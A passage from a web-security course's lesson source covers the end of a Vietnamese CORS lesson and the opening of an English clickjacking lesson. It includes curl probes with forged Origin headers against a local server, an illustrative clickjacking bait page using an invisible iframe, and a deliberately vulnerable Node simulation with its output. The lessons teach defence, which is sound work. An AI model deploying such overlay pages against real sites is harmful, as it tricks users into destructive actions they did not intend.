<td>Tắt chống CSRF vì nghĩ "CORS đã chặn tên miền khác"</td>
<td><code>POST</code> / <code>GET</code> đơn giản chạy xong trên server trước khi trình duyệt xét CORS.</td>
<td>Giữ nguyên phòng thủ CSRF đầy đủ (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>) song song với CORS chặt.</td>
</tr>
<tr>
<td>Cấu hình header CORS ở cả Nginx lẫn Express</td>
<td>Sinh ra hai header <code>Access-Control-Allow-Origin</code> trùng nhau, trình duyệt chặn sạch mọi request!</td>
<td>Chỉ đặt CORS ở đúng một tầng (thường là backend) để Nginx chuyển tiếp nguyên vẹn.</td>
</tr>
</tbody>
</table>

<p>Bộ 4 lệnh <code>curl</code> tự kiểm nhanh ngay sau khi bạn dựng API cục bộ hoặc staging (lệnh minh hoạ để bạn tự chạy với server của mình trên <code>127.0.0.1</code> — không kèm <code>.out</code>):</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Kiem phan chieu Origin tuy y — phan hoi KHONG DUOC co Access-Control-Allow-Origin</span>
curl -i -H <span class="tok-string">"Origin: https://evil.example"</span> http://127.0.0.1:4000/api/student/profile

<span class="tok-comment"># 2. Kiem gia mao tien to/subdomain — KHONG DUOC tra ACAO</span>
curl -i -H <span class="tok-string">"Origin: https://app.labflow.vn.evil.example"</span> http://127.0.0.1:4000/api/student/profile

<span class="tok-comment"># 3. Kiem tin cay Origin: null tu iframe sandbox — KHONG DUOC tra ACAO: null</span>
curl -i -H <span class="tok-string">"Origin: null"</span> http://127.0.0.1:4000/api/student/profile

<span class="tok-comment"># 4. Kiem Preflight OPTIONS — nguon hop le nhan 204 + Vary: Origin; nguon la nhan 403</span>
curl -i -X OPTIONS -H <span class="tok-string">"Origin: https://evil.example"</span> -H <span class="tok-string">"Access-Control-Request-Method: DELETE"</span> http://127.0.0.1:4000/api/student/profile</code></pre>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Vì sao trình duyệt chặn <code>Access-Control-Allow-Origin: *</code> khi <code>credentials: 'include'</code>, và lập trình viên hay mắc sai lầm gì khi sửa lỗi đó?"</strong><br>
  <em>Trả lời ngắn:</em> Chuẩn Fetch cấm ghép <code>*</code> với credentials để ngăn việc chỉ một ký tự vô tình mở toàn bộ dữ liệu đăng nhập của người dùng cho cả internet. Sai lầm kinh điển là "chữa cháy" bằng cách phản chiếu nguyên <code>req.headers.origin</code> (hoặc viết <code>origin: true</code> bên Express / <code>allowedOriginPatterns("*")</code> bên Spring Boot) kèm <code>credentials: true</code> — gây ra đúng thảm hoạ mà trình duyệt cố ngăn chặn. Cách sửa đúng là đối chiếu danh sách trắng khớp chính xác từng nguồn gốc.</li>
  <li><strong>"Backend của tôi đã cấu hình danh sách trắng CORS cực chặt, vậy có tắt được chống CSRF không?"</strong><br>
  <em>Trả lời ngắn:</em> Không. CORS là chốt kiểm soát <em>quyền đọc</em> ở trình duyệt, không phải chốt chặn <em>lệnh ghi</em> ở server. Các request khác nguồn đơn giản (<code>GET</code>, hoặc <code>POST</code> dạng form / <code>text/plain</code>) bỏ qua hoàn toàn bước thăm dò <code>OPTIONS</code> và đi thẳng vào server — mang theo cookie bất cứ khi nào cookie đủ điều kiện gửi (như <code>SameSite=None; Secure</code>, <code>GET</code> cấp cao nhất dưới <code>SameSite=Lax</code>, hay từ subdomain cùng site); server đã sửa xong dữ liệu trước khi trình duyệt ẩn câu trả lời. Mọi endpoint đổi trạng thái dùng cookie vẫn bắt buộc phải có phòng thủ CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>).</li>
  <li><strong>"Vì sao tin <code>Origin: null</code> lại nguy hiểm, và tại sao phản hồi CORS động bắt buộc phải có <code>Vary: Origin</code>?"</strong><br>
  <em>Trả lời ngắn:</em> Bất kỳ trang độc nào cũng ép được trình duyệt gửi <code>Origin: null</code> chỉ bằng một thẻ <code>&lt;iframe sandbox="allow-scripts"&gt;</code>, nên cho <code>'null'</code> vào danh sách trắng kèm credentials sẽ làm lộ dữ liệu đăng nhập mỗi khi cookie được gửi kèm (như <code>SameSite=None; Secure</code> hoặc trình duyệt cũ/không mặc định <code>Lax</code>). Còn <code>Vary: Origin</code> báo cho CDN và reverse proxy tách khoang bộ nhớ đệm theo từng <code>Origin</code>, tránh trả nhầm header <code>ACAO</code> của trang này cho trang khác.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li>Chạy lần lượt cả 4 kịch bản demo trên máy bạn để quan sát từng dòng header thật:<br>
  <code>node chay/sec-5-2-cors/01-cors-loi-va-khai-thac.mjs</code><br>
  <code>node chay/sec-5-2-cors/02-regex-bypass-va-preflight.mjs</code><br>
  <code>node chay/sec-5-2-cors/03-cors-chuan-production.mjs</code><br>
  <code>node --test chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</code></li>
  <li>Mở tệp <code>chay/sec-5-2-cors/03-cors-chuan-production.mjs</code> và tìm dòng chú thích <code>// TODO (Bai tap Thuc hanh)</code> bên trong hàm <code>createHardenedCorsApp</code> (nằm trong nhánh <code>if (method === 'OPTIONS')</code>). Hiện tại, nếu một Origin hợp lệ gửi preflight xin <code>Access-Control-Request-Method: PATCH</code> (một phương thức thật mà trình duyệt gửi được qua <code>fetch()</code> nhưng KHÔNG nằm trong danh sách trắng <code>ALLOWED_METHODS</code> — lưu ý các phương thức bị cấm như <code>TRACE</code> hay <code>CONNECT</code> vốn đã bị <code>fetch()</code> chặn ngay trên trình duyệt trước khi có preflight), server vẫn trả về mã <code>204</code>.</li>
  <li>Bổ sung chốt kiểm phương thức Preflight ngay dưới dòng <code>// TODO</code> đó: lấy <code>const reqMethod = (h['access-control-request-method'] ?? '').toUpperCase();</code> rồi kiểm tra nếu <code>!ALLOWED_METHODS.has(reqMethod)</code> thì trả về <code>{ status: 405, headers: { ...resHeaders, 'content-type': 'application/json' }, body: { error: 'CORS_METHOD_NOT_ALLOWED' } }</code> và KHÔNG gắn bất kỳ header <code>Access-Control-Allow-*</code> nào.</li>
  <li>Mở tệp <code>chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</code> và viết thêm bài test số 8 kiểm chứng: gói <code>OPTIONS</code> từ <code>https://app.labflow.vn</code> xin phương thức <code>Access-Control-Request-Method: PATCH</code> phải nhận mã <code>405</code> và <code>res.headers['access-control-allow-origin'] === undefined</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> chạy <code>node --test chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</code> in ra <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, đồng thời Demo 3 vẫn giữ mã <code>204</code> cho preflight <code>DELETE</code> hợp lệ.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Same-Origin Policy / SOP (Chính sách cùng nguồn gốc)</span><span class="v">Luật cách ly mặc định của trình duyệt, chặn JavaScript ở nguồn gốc này đọc phản hồi trả về từ nguồn gốc khác.</span></div>
<div class="kv"><span class="k">Origin (Nguồn gốc)</span><span class="v">Bộ ba chính xác <code>(giao thức, tên miền, cổng)</code> — chỉ cần khác một thành phần là thành khác nguồn gốc.</span></div>
<div class="kv"><span class="k">CORS (Chia sẻ tài nguyên khác nguồn gốc)</span><span class="v">Các header phản hồi HTTP do server gắn để nới lỏng có kiểm soát tấm kính SOP cho những nguồn gốc tin cậy.</span></div>
<div class="kv"><span class="k">Preflight request (Yêu cầu thăm dò OPTIONS)</span><span class="v">Gói tin <code>OPTIONS</code> không kèm cookie mà trình duyệt tự gửi trước các request phức tạp (<code>PUT</code>/<code>DELETE</code>, JSON, header tuỳ chỉnh).</span></div>
<div class="kv"><span class="k">Origin reflection (Phản chiếu Origin)</span><span class="v">Lỗ hổng nặng khi server chép nguyên <code>req.headers.origin</code> vào <code>Access-Control-Allow-Origin</code> kèm <code>credentials: true</code>.</span></div>
<div class="kv"><span class="k">Origin: null (Nguồn gốc mờ null)</span><span class="v">Giá trị chuỗi trình duyệt gửi từ <code>iframe sandbox</code>, tệp <code>file://</code> hoặc một số redirect — tuyệt đối không đưa vào danh sách trắng.</span></div>
<div class="kv"><span class="k">Vary: Origin (Phân tách cache theo Origin)</span><span class="v">Header báo cho CDN, Nginx và cache trình duyệt lưu riêng từng bản phản hồi theo <code>Origin</code> gọi tới.</span></div>
<div class="kv"><span class="k">Access-Control-Expose-Headers (Header cho phép JS đọc)</span><span class="v">Danh sách trắng các header phản hồi ngoài nhóm mặc định (như <code>X-Request-Id</code>) mà JavaScript khác nguồn được phép đọc.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li><strong>SOP</strong> do trình duyệt thực thi (không phải server hay <code>curl</code>); <strong>CORS</strong> là cơ chế nới lỏng có kiểm soát SOP, tuyệt đối không thay thế phân quyền phía server hay phòng thủ CSRF.</li>
  <li>Trình duyệt chặn <code>Access-Control-Allow-Origin: *</code> đi kèm <code>Access-Control-Allow-Credentials: true</code> — đừng bao giờ "chữa cháy" bằng phản chiếu <code>Origin</code> (Express <code>origin: true</code> hay Spring <code>allowedOriginPatterns("*")</code>).</li>
  <li>Tự kiểm bằng <code>startsWith</code>, <code>endsWith</code>, regex quên thoát dấu chấm, subdomain HTTP hay chuỗi <code>Origin: null</code> đều rất dễ bị vượt; hãy chuẩn hoá danh sách trắng bằng <code>new URL()</code> lúc khởi động rồi đối chiếu chính xác bằng <code>Set.has()</code>.</li>
  <li>Request đơn giản khác nguồn (<code>GET</code>, <code>POST</code> dạng form/<code>text/plain</code>) bỏ qua <code>OPTIONS</code> và đổi dữ liệu server trước khi trình duyệt xét CORS — luôn giữ chặt lớp chống CSRF của Bài 5.1.</li>
  <li>Luôn trả <code>Vary: Origin</code> mỗi khi <code>ACAO</code> thay đổi động, tách biệt route công khai <code>*</code> (không credentials) với route có xác thực, và chỉ cấu hình CORS ở đúng một tầng (backend HOẶC Nginx, không đặt cả hai).</li>
  <li>Khoá mọi quy tắc CORS bằng bộ test hồi quy <code>node:test</code> chạy tự động trong CI để không lần sửa nóng nào âm thầm mở lại lỗ hổng đọc dữ liệu khác nguồn.</li>
</ul>

<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Cross-Origin Resource Sharing (CORS)</span><span class="lc-sub">Tài liệu trình duyệt chuẩn mực nhất về Simple Request, Preflight OPTIONS, credentials và từng header Access-Control-*.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cors" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — CORS</span><span class="lc-sub">Kho bài lab tương tác miễn phí luyện thực chiến phản chiếu Origin, khai thác Origin: null qua sandbox, XSS subdomain và intranet CORS.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/942.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-942: Permissive Cross-domain Policy with Untrusted Domains</span><span class="lc-sub">Đặc tả chính thức về điểm yếu cấu hình chính sách liên miền quá lỏng hay được trích dẫn trong báo cáo pentest và audit.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/346.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-346: Origin Validation Error</span><span class="lc-sub">Phân tích chi tiết các lỗi kiểm tra Origin (tiền tố, hậu tố, regex) và cách khắc phục chuẩn bằng danh sách trắng chính xác.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/resources/middleware/cors.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">Express Official Docs — middleware cors</span><span class="lc-sub">Tài liệu chính thức của Express về hàm kiểm tra origin động, credentials, cache preflight và hành vi phản chiếu của origin: true.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/integrations/cors.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — Tích hợp CORS</span><span class="lc-sub">Hướng dẫn chính thức Spring Security 6 về cách nối CorsConfigurationSource vào SecurityFilterChain để Preflight OPTIONS chạy an toàn.</span></span>
</a>
<a class="link-card" href="/courses/nginx" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Đọc thêm: Khoá Nginx</span><span class="lc-sub">Đưa frontend Next.js và API Express sau cùng một reverse proxy để gọi cùng Origin và tránh lỗi trùng header CORS trên production.</span></span>
</a>
<a class="link-card" href="/courses/spring-boot" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Đọc thêm: Khoá Spring Boot</span><span class="lc-sub">Làm chủ chuỗi lọc Spring Security trên Spring Boot 3, cấu hình theo môi trường và viết test bảo mật tự động với MockMvc.</span></span>
</a>
</div>
`,
    },
    {
      title: "5.3 — Clickjacking and framing|||5.3 — Clickjacking và nhúng khung",
      slug: "sec-5-3-clickjacking",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc cơ chế tấn công Clickjacking (lớp iframe trong suốt đánh lừa cú bấm dù đã có CSRF token và JS frame-buster), nắm vững chuẩn CSP frame-ancestors, X-Frame-Options, SameSite cookie trong iframe và Sec-Fetch-Dest trên Node.js/Express/Next.js/Nginx và Spring Boot kèm 7 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 5 · Lesson 5.3 · CSRF, CORS and clickjacking</span>
<h2>When a fake button sits behind glass — Clickjacking, X-Frame-Options, and CSP frame-ancestors</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>, you stopped attackers from forging background requests with CSRF tokens, and in <a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>, you prevented cross-origin scripts from reading your API responses. Now face a third browser attack that slips right past CSRF tokens: what if an attacker loads <em>your real webpage</em> inside a nearly invisible <code>&lt;iframe&gt;</code>, aligns your real "Confirm delete" button pixel-for-pixel on top of a fake "Claim free milk-tea voucher" button, and tricks the victim into clicking it themselves? That attack is <strong>Clickjacking</strong> (also called <strong>UI redressing</strong>) — tracked as <strong>CWE-1021</strong> and mapped in <strong>OWASP Top 10:2025</strong> under <strong>A02:2025 Security Misconfiguration</strong> (formerly <strong>A05:2021 Security Misconfiguration</strong>) and <strong>A06:2025 Insecure Design</strong> (formerly <strong>A04:2021 Insecure Design</strong>). In this lesson you will see why CSRF tokens and JavaScript frame-busters fail against Clickjacking, master <code>Content-Security-Policy: frame-ancestors</code> alongside <code>X-Frame-Options</code>, <code>SameSite</code> cookies, and <code>Sec-Fetch-Dest</code> across Node.js/Express, Next.js, Nginx, and Spring Boot, and lock every framing rule down with seven automated regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every Clickjacking proof-of-concept and local two-server framing demo in this lesson runs strictly on your own machine (in-memory Node.js scripts or <code>127.0.0.1</code>). Never embed someone else's website, a university portal, or a classmate's production app inside a deceptive iframe without explicit written permission.</div>

<h3>1. What is Clickjacking — and why CSRF tokens do not stop it</h3>
<p>Start with an everyday picture. Imagine you walk up to a charity donation box with a cheerful green sign reading <em>"Press here to win a free milk-tea voucher!"</em> What you cannot see is that a trickster has taped a crystal-clear sheet of glass right over the box, and mounted on that transparent glass — lined up to the exact millimeter above the green sign — is the red "Confirm bank transfer" button of your own banking tablet. When your finger presses where you see "Claim voucher", your finger actually hits the invisible glass layer first and presses "Confirm bank transfer" for real.</p>
<p>On the web, that transparent sheet of glass is an HTML <code>&lt;iframe&gt;</code> styled with <code>opacity: 0.0001</code> (or <code>opacity: 0</code>) and a higher <code>z-index</code> than the visible bait page beneath it. Because HTML allows any webpage to embed another webpage inside an <code>&lt;iframe&gt;</code> <em>unless the target server explicitly forbids it via HTTP response headers</em>, an attacker hosting <code>https://free-voucher.example</code> can frame <code>https://app.labflow.vn/account/delete-booking?id=42</code>, line up LabFlow's red "Confirm cancel Lab B301" button directly over a green "Claim voucher" button, and wait for a logged-in student to click once.</p>
<p>Think of a real campus or SWP391 situation: you stay signed into your LabFlow booking dashboard or a cloud admin console in one browser tab. A teammate or stranger posts a "free game skin / lucky wheel" link in Discord. You open it, click the big green "Spin now" button, and nothing appears to happen on screen — yet behind the scenes your click just landed on the real "Delete lab reservation", "Approve OAuth app", or "Change account settings" button inside an invisible iframe!</p>
<p><strong>What if a developer says "We already put a Synchronizer CSRF token on every form from Lesson 5.1 — so Clickjacking cannot touch us"?</strong> That is one of the most common misconceptions in web security! In CSRF, the attacker's page tries to <em>guess or forge</em> a request without loading your real UI, so a CSRF token stops it. In Clickjacking, the browser loads <strong>your own genuine webpage</strong> inside the iframe — complete with your own valid, freshly issued CSRF token already embedded inside your own HTML form! When the victim clicks, they are legitimately triggering your own UI with your own valid CSRF token.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Victim has an active session in frame context</span><span class="lz-d">Student <code>an_sv</code> is signed into <code>https://app.labflow.vn</code>, <strong>and</strong> the target action works inside an iframe (because the session cookie uses <code>SameSite=None</code>, the bait page is same-site such as a sibling subdomain, or the page needs no session cookie).</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Attacker overlays invisible iframe</span><span class="lz-d"><code>https://free-voucher.example</code> places a visible decoy button at <code>z-index: 1</code> and a nearly transparent LabFlow <code>&lt;iframe&gt;</code> at <code>z-index: 2</code> aligned over the exact same coordinates.</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Victim clicks the decoy</span><span class="lz-d"><code>an_sv</code> aims for "Claim free voucher", but the click is intercepted by the invisible top layer — landing directly on LabFlow's real "Confirm delete" button.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Real UI submits valid CSRF token</span><span class="lz-d">LabFlow's own page submits <code>POST /api/bookings/42/delete</code> with its own valid CSRF token. The server cannot tell the click was hijacked and executes the deletion.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-3-clickjacking-a1.webp" alt="How clickjacking works: a nearly transparent iframe holding a sensitive red delete button floats directly over a visible green decoy prize button, hijacking the user's click onto the hidden layer."></p>
<p><em>Above:</em> the two-layer sandwich behind every Clickjacking attack. Notice that the attacker never breaks your password, never injects JavaScript into your site (unlike XSS), and never has to forge your CSRF token — the attacker steals your user's <em>eyes and mouse pointer</em>.</p>

<p><strong>Put Clickjacking side by side with CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>) and XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>)</strong> so you never mix them up in a code review or interview:</p>
<table>
  <thead>
    <tr>
      <th>Dimension</th>
      <th>XSS (Lesson 2.1)</th>
      <th>CSRF (Lesson 5.1)</th>
      <th>Clickjacking (This lesson)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>How the attack executes</td>
      <td>Attacker's JavaScript runs <em>inside</em> your origin</td>
      <td>Attacker's page fires a hidden HTTP request silently</td>
      <td>Attacker overlays your real page in a hidden <code>&lt;iframe&gt;</code> and hijacks a real click</td>
    </tr>
    <tr>
      <td>Does victim need to click?</td>
      <td>Often no (runs on page load)</td>
      <td>No (auto-submitting form / link)</td>
      <td><strong>Yes</strong> — at least one mouse click, tap, or drag-and-drop</td>
    </tr>
    <tr>
      <td>Stopped by CSRF token?</td>
      <td>No</td>
      <td><strong>Yes</strong></td>
      <td><strong>No</strong> — your own embedded page already holds a valid CSRF token!</td>
    </tr>
    <tr>
      <td>Stopped by <code>SameSite=Lax</code>?</td>
      <td>No</td>
      <td>Mostly (with 5 blind spots)</td>
      <td>Helps for cross-site cookies, <strong>NOT</strong> for <code>SameSite=None</code>, same-site sibling subdomains, or unauthenticated flows</td>
    </tr>
    <tr>
      <td>Primary defense</td>
      <td>Output encoding + sanitization + Strict CSP</td>
      <td><code>SameSite=Lax</code> + <code>Sec-Fetch-Site</code>/<code>Origin</code> + CSRF token</td>
      <td><code>CSP: frame-ancestors</code> + <code>X-Frame-Options</code> fallback + <code>SameSite</code> + <code>Sec-Fetch-Dest</code></td>
    </tr>
  </tbody>
</table>

<p>Here is what a minimal Clickjacking bait page looks like in plain HTML and CSS (illustrative PoC — not executed in Node; notice how CSS classes do all the alignment so the invisible iframe sits directly over the green button):</p>
<pre><code class="language-html"><span class="tok-comment">&lt;!-- Hosted on https://free-voucher.example/voucher (illustrative PoC only) --&gt;</span>
&lt;style&gt;
  .stage { position: relative; width: 420px; height: 340px; }
  .decoy-btn {
    position: absolute; left: 140px; top: 260px; width: 220px; height: 44px;
    background: #16a34a; color: #ffffff; z-index: 1;
  }
  .victim-frame {
    position: absolute; left: 0; top: 0; width: 420px; height: 340px;
    border: 0; opacity: 0.0001; z-index: 2;
  }
&lt;/style&gt;
&lt;div class="stage"&gt;
  &lt;button class="decoy-btn" type="button"&gt;Claim free milk-tea voucher!&lt;/button&gt;
  &lt;iframe class="victim-frame"
          src="https://app.labflow.vn/account/delete-booking?id=42"&gt;&lt;/iframe&gt;
&lt;/div&gt;</code></pre>

<h3>2. See it with your own eyes: why CSRF tokens and JS frame-busters both fail</h3>
<p>Before we build the real defense, let us run <strong>Demo 1</strong> (<code>chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</code>) on your machine using pure Node.js (zero npm installs). It proves two facts that surprise almost every junior developer:</p>
<ol>
  <li><strong>Attack 1:</strong> Even though LabFlow's <code>POST /api/bookings/42/delete</code> strictly validates a per-session CSRF token, the victim's click lands on LabFlow's own button inside the invisible iframe — so LabFlow sends its own genuine CSRF token and deletes Booking #42!</li>
  <li><strong>Attack 2:</strong> Suppose a developer tries the old "JavaScript frame-buster" trick: <code>if (window.top !== window.self) { window.top.location = window.self.location; }</code>. The attacker simply adds <strong>one HTML attribute</strong> — <code>sandbox="allow-forms"</code> (or <code>sandbox="allow-forms allow-scripts"</code> without <code>allow-top-navigation</code>) — to the <code>&lt;iframe&gt;</code>! The browser's own sandbox feature obeys the attacker, blocks JavaScript or blocks top-level navigation, neutralizes the frame-buster completely, and still lets the HTML form submit Booking #43's deletion!</li>
</ol>
<div class="callout warn"><strong>Important precondition in modern browsers:</strong> Simply being logged in is <em>not</em> always enough for cross-site Clickjacking today, because modern browsers default cookies without an explicit attribute to <code>SameSite=Lax</code> — withholding them inside cross-site <code>&lt;iframe&gt;</code>s. For the attack to fire against an authenticated action, at least one of three conditions must hold: (1) the cookie uses <code>SameSite=None</code> (which Demo 1 intentionally models below), (2) the attacker hosts the bait page on a <strong>same-site</strong> origin (such as a sibling subdomain), or (3) the target action needs no session cookie (such as public forms or unauthenticated consent steps). As you will see in <strong>Section 4 (Layer 3)</strong>, <code>SameSite</code> is a helpful secondary cushion — it never replaces <code>CSP: frame-ancestors</code>.</div>
<pre><code class="language-javascript"><span class="tok-comment">// Save as chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</span>
<span class="tok-comment">// Run: node chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</span>
<span class="tok-comment">// Deliberately vulnerable local LabFlow app (in memory) proving why:</span>
<span class="tok-comment">// 1. A valid CSRF token does NOT stop Clickjacking.</span>
<span class="tok-comment">// 2. A JavaScript frame-buster is defeated by &lt;iframe sandbox="allow-forms"&gt;.</span>

const state = {
  bookings: new Map([
    ['42', { id: '42', owner: 'an_sv', room: 'Lab B301', status: 'ACTIVE' }],
    ['43', { id: '43', owner: 'an_sv', room: 'Lab B302', status: 'ACTIVE' }],
  ]),
  sessions: new Map([
    ['sid-an-5301', { user: 'an_sv', csrfToken: 'csrf-real-token-98a7b6', sameSite: 'None' }],
  ]),
};

function renderVulnerableLabFlowPage(bookingId, sessionId, { includeJsFrameBuster = false } = {}) {
  const session = state.sessions.get(sessionId);
  if (!session) return { status: 401, headers: {}, body: 'Unauthorized' };
  const booking = state.bookings.get(bookingId);
  if (!booking) return { status: 404, headers: {}, body: 'Booking not found' };

  return {
    status: 200,
    headers: {
      'content-type': 'text/html; charset=utf-8',
      <span class="tok-comment">// BUG: Missing Content-Security-Policy: frame-ancestors 'none'</span>
      <span class="tok-comment">// BUG: Missing X-Frame-Options: DENY</span>
    },
    jsFrameBuster: includeJsFrameBuster,
    button: {
      label: 'Xac nhan huy phong ' + booking.room,
      rect: { x: 140, y: 260, w: 220, h: 44 },
      action: 'POST /api/bookings/' + booking.id + '/delete',
      csrfToken: session.csrfToken, <span class="tok-comment">// Real CSRF token embedded in LabFlow's own HTML!</span>
    },
  };
}

function handleDeleteBooking({ bookingId, sessionId, csrfToken }) {
  const session = state.sessions.get(sessionId);
  if (!session) return { status: 401, error: 'NO_SESSION' };
  if (csrfToken !== session.csrfToken) return { status: 403, error: 'INVALID_CSRF_TOKEN' };

  const booking = state.bookings.get(bookingId);
  if (!booking || booking.owner !== session.user) return { status: 404, error: 'NOT_FOUND' };

  booking.status = 'DELETED';
  return { status: 200, message: 'Booking #' + booking.id + ' (' + booking.room + ') DELETED' };
}

function simulateClickjackingAttack({
  scenarioName, attackerOrigin, iframeSandbox, bookingId, includeJsFrameBuster, userClickPoint,
}) {
  console.log('&#92;n=== ' + scenarioName + ' ===');
  const sessionId = 'sid-an-5301';
  const session = state.sessions.get(sessionId);
  const page = renderVulnerableLabFlowPage(bookingId, sessionId, { includeJsFrameBuster });

  const hasFrameAncestors = Boolean(page.headers['content-security-policy']);
  const hasXfo = Boolean(page.headers['x-frame-options']);
  console.log('Attacker page :', attackerOrigin + '/voucher');
  console.log('Target headers: CSP=' + (hasFrameAncestors ? page.headers['content-security-policy'] : '(missing)') +
    ' | XFO=' + (hasXfo ? page.headers['x-frame-options'] : '(missing)'));
  console.log('Cookie policy : SameSite=' + session.sameSite + ' (attached inside cross-site iframe)');

  if (page.jsFrameBuster) {
    const scriptsAllowed = !iframeSandbox || iframeSandbox.includes('allow-scripts');
    const topNavAllowed = !iframeSandbox || iframeSandbox.includes('allow-top-navigation');
    if (scriptsAllowed &amp;&amp; topNavAllowed) {
      console.log('JS frame-buster: top.location redirect SUCCEEDED -&gt; attack stopped');
      return;
    }
    console.log('JS frame-buster: NEUTRALIZED by iframe sandbox="' + iframeSandbox + '" (top navigation blocked)');
  }

  const b = page.button.rect;
  const hitRealButton =
    userClickPoint.x &gt;= b.x &amp;&amp; userClickPoint.x &lt;= b.x + b.w &amp;&amp;
    userClickPoint.y &gt;= b.y &amp;&amp; userClickPoint.y &lt;= b.y + b.h;

  console.log('Victim sees   : Decoy button "Nhan voucher tra sua 0d" at (140, 260)');
  console.log('Victim clicks : (' + userClickPoint.x + ', ' + userClickPoint.y + ') -&gt; hits invisible LabFlow button "' + page.button.label + '"? ' + hitRealButton);

  if (hitRealButton) {
    const res = handleDeleteBooking({ bookingId, sessionId, csrfToken: page.button.csrfToken });
    console.log('CSRF check    : PASSED (token="' + page.button.csrfToken + '" came from LabFlow own DOM)');
    console.log('Server result : HTTP ' + res.status + ' -&gt; ' + res.message);
  }
}

simulateClickjackingAttack({
  scenarioName: 'Attack 1: Invisible iframe defeats a CSRF-protected button',
  attackerOrigin: 'https://free-voucher.example',
  iframeSandbox: null, bookingId: '42', includeJsFrameBuster: false, userClickPoint: { x: 210, y: 280 },
});
simulateClickjackingAttack({
  scenarioName: 'Attack 2: sandbox="allow-forms" kills JavaScript frame-busting',
  attackerOrigin: 'https://free-voucher.example',
  iframeSandbox: 'allow-forms', bookingId: '43', includeJsFrameBuster: true, userClickPoint: { x: 210, y: 280 },
});

console.log('&#92;nFinal booking states in LabFlow DB:');
for (const b of state.bookings.values()) {
  console.log('  #' + b.id + ' | ' + b.room + ' | owner=' + b.owner + ' | status=' + b.status);
}</code></pre>
<p>Real output from running <code>node chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</code>:</p>
<div class="out">=== Attack 1: Invisible iframe defeats a CSRF-protected button ===
Attacker page : https://free-voucher.example/voucher
Target headers: CSP=(missing) | XFO=(missing)
Cookie policy : SameSite=None (attached inside cross-site iframe)
Victim sees   : Decoy button "Nhan voucher tra sua 0d" at (140, 260)
Victim clicks : (210, 280) -&gt; hits invisible LabFlow button "Xac nhan huy phong Lab B301"? true
CSRF check    : PASSED (token="csrf-real-token-98a7b6" came from LabFlow own DOM)
Server result : HTTP 200 -&gt; Booking #42 (Lab B301) DELETED

=== Attack 2: sandbox="allow-forms" kills JavaScript frame-busting ===
Attacker page : https://free-voucher.example/voucher
Target headers: CSP=(missing) | XFO=(missing)
Cookie policy : SameSite=None (attached inside cross-site iframe)
JS frame-buster: NEUTRALIZED by iframe sandbox="allow-forms" (top navigation blocked)
Victim sees   : Decoy button "Nhan voucher tra sua 0d" at (140, 260)
Victim clicks : (210, 280) -&gt; hits invisible LabFlow button "Xac nhan huy phong Lab B302"? true
CSRF check    : PASSED (token="csrf-real-token-98a7b6" came from LabFlow own DOM)
Server result : HTTP 200 -&gt; Booking #43 (Lab B302) DELETED

Final booking states in LabFlow DB:
  #42 | Lab B301 | owner=an_sv | status=DELETED
  #43 | Lab B302 | owner=an_sv | status=DELETED</div>

